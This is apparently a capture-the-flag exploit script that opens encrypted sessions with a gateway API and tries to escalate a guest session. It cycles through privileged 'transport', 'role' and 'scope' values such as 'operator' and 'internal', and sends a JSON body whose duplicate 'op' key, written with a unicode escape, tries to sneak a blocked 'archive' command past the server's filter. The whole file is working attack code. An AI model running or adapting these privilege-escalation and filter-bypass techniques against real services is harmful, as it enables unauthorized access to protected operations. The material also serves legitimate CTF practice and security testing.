#!/usr/bin/env python3
"""Handshake with transport/channel extras; then check status.channel and whether a
bypass dispatch of 'archive' is still blocked."""
import sys, json, base64, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def hs_body(tok, extra):
    priv = ec.generate_private_key(ec.SECP256R1())
    pub = priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)
    body = {"guest_token": tok, "client_pub": gw.b64e(pub)}; body.update(extra)
    st, hd, b = gw.http_post_json("/api/transport/handshake", body)
    if st != 200: return None, None, st, b
    j = json.loads(b)
    sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), base64.b64decode(j["server_pub"]))
    shared = priv.exchange(ec.ECDH(), sp)
    key = HKDF(algorithm=hashes.SHA256(), length=32, salt=base64.b64decode(j["salt"]), info=gw.INFO).derive(shared)
    return AESGCM(key), j["sid"], st, b

def call(g, pt, seqbox):
    seqbox[0] += 1; seq = seqbox[0]; iv = os.urandom(12)
    out = g[0].encrypt(iv, pt, gw.cj({"seq": seq, "sid": g[1], "v": 1}))
    env = {"sid": g[1], "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, b = gw.http_post_json("/api/gateway", env)
    if st != 200: return st, b
    j = json.loads(b)
    if "error" in j: return st, json.dumps(j).encode()
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g[0].decrypt(base64.b64decode(j["iv"]), buf, gw.cj({"seq": j["seq"], "sid": g[1], "v": 1}))

def main():
    extras = [{"transport": "oa"}, {"transport": "operator"}, {"transport": "operator-access"},
              {"transport": "operator_access"}, {"transport": "console"}, {"transport": "gw/v2"},
              {"transport": "v2"}, {"transport": "internal"}, {"transport": "ops"},
              {"transport": "oa", "channel": "oa", "role": "operator", "scope": "operator"}]
    st, hd, b = gw.http_post_json("/api/session", {}); tok = json.loads(b)["guest_token"]
    time.sleep(0.8)
    for ex in extras:
        g, sid, st, b = hs_body(tok, ex)
        if g is None:
            print("HSFAIL", ex, st, b[:80], flush=True); time.sleep(0.8); continue
        seqbox = [0]
        ch = "?"
        try:
            st1, r1 = call((g, sid), b'{"op":"status","args":{}}', seqbox)
            ch = json.loads(r1).get("channel") if st1 == 200 else r1[:60]
        except Exception as e:
            ch = "exc " + str(e)[:40]
        time.sleep(0.5)
        try:
            st2, r2 = call((g, sid), ('{"op":"status","\\u006fp":"archive","args":{}}').encode(), seqbox)
            arch = (st2, r2[:60])
        except Exception as e:
            arch = ("exc", str(e)[:40])
        print(json.dumps(ex), "=> hs_ok sid", sid[:8], "status.channel", ch, "archive", arch, flush=True)
        time.sleep(0.8)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
